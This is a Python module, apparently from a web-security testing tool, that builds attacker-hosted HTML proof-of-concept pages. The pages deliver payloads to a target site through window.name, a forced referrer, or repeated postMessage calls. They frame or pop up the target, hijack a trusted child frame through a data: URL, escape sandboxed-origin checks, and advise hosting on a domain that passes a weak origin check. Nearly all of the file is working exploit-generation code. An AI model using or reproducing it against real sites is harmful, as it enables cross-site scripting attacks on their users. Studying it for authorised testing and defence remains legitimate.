"""A page to host yourself that carries out a finding no plain link can: a message, a window name, a referrer."""
from __future__ import annotations

import json
from html import escape

from . import passive
from .capture import Entry
from .hunt import ATTACKER, Signal

SOURCES = ("message to handler", "window.name", "document.referrer")
SANDBOX = "allow-scripts allow-popups allow-modals"


class NoPage(LookupError):
    """There is nothing to host, and this says why."""


def possible(s: Signal) -> bool:
    return s.source.startswith(SOURCES) and s.status in ("runs", "csp", "raw", "reaches") and not s.evidence.get("via")


def js(value) -> str:
    """A value as script text that can't end the script it stands in."""
    return json.dumps(value).replace("<", "\\u003c").replace("\u2028", "\\u2028").replace("\u2029", "\\u2029")


def build(s: Signal, page: Entry, payload: str, message: str | None) -> str:
    """``message`` is what the replay really sent, with the payload in it."""
    url, head = s.where, "<!doctype html>\n<meta charset=utf-8>\n"
    if s.source == "window.name":
        return f"{head}<script>\nwindow.name = {js(payload)};\nlocation = {js(url)};\n</script>\n"
    if s.source == "document.referrer":
        return (f"{head}<meta name=referrer content=unsafe-url>\n<script>\nhistory.replaceState(0, '', '/' + encodeURI({js(payload)}));\nlocation = {js(url)};\n</script>\n")
    if not s.source.startswith("message to handler") or message is None:
        raise NoPage("only messages, window.name and the referrer need a page of their own. The LINK line already does this one")
    e = s.evidence
    if e.get("via"):
        raise NoPage("this one goes over a port or a channel, and the OVER line says how to get it. That part is yours to write")
    seat, _, number = e["seat"].partition(":")
    framed, opened = passive.frameable(page), passive.openable(page)
    window = opened and seat not in ("parent", "top", "frame")
    frame = framed and seat != "opener" and not (seat == "sandbox" and window)      # opened, it is signed in. A frame often isn't
    if not frame and not window:
        raise NoPage("the page's headers keep other sites from framing it or holding on to its window, so nothing can send it a message")
    data = f"JSON.parse({js(message)})" if e["as"] == "object" else js(message)
    times = e.get("times") or 1
    every, most = max(5, 500 // times), 40 * times
    if seat == "frame":         # the page trusts a frame of its own: send that frame to a page of ours, and it is still the same frame
        inner = f"<script>setInterval(function(){{parent.postMessage({data},'*')}},{every})</script>"
        return f"{head}<iframe id=f src=\"{escape(url)}\" width=1200 height=800></iframe>\n<script>\nf.onload = function () {{ f.contentWindow.frames[{number}].location = 'data:text/html,' + encodeURIComponent({js(inner)}); }};\n</script>\n"
    hold = f"var held, sent = 0, data = {data};\nsetInterval(function () {{\n  if (sent++ > {most}) return;\n  if (held) held.postMessage(data, '*');\n  if (window.f) f.contentWindow.postMessage(data, '*');\n}}, {every});\n"
    button = f"<button onclick=\"held = window.open('{escape(url.replace(chr(39), '%27'))}')\">Open</button>\n" if window else ""
    body = f"{button}{f'<iframe id=f src={chr(34)}{escape(url)}{chr(34)} width=1200 height=800></iframe>{chr(10)}' if frame else ''}<script>\n{hold}</script>\n"
    if seat == "sandbox" or e["sent_from"] == "null":
        # Everything a sandboxed frame does has the origin "null". What it opens inherits that, unless we let it out.
        escapes = "" if seat == "sandbox" else " allow-popups-to-escape-sandbox"
        return f"{head}<iframe sandbox=\"{SANDBOX}{escapes}\" width=1200 height=900 srcdoc=\"{escape(body)}\"></iframe>\n"
    if e["sent_from"] != f"https://{ATTACKER}":
        head += f"<!-- The page checks who sends this, and badly. Host this on {e['sent_from'].replace(ATTACKER, 'YOUR-SITE')} or another name that passes. -->\n"
    return head + body
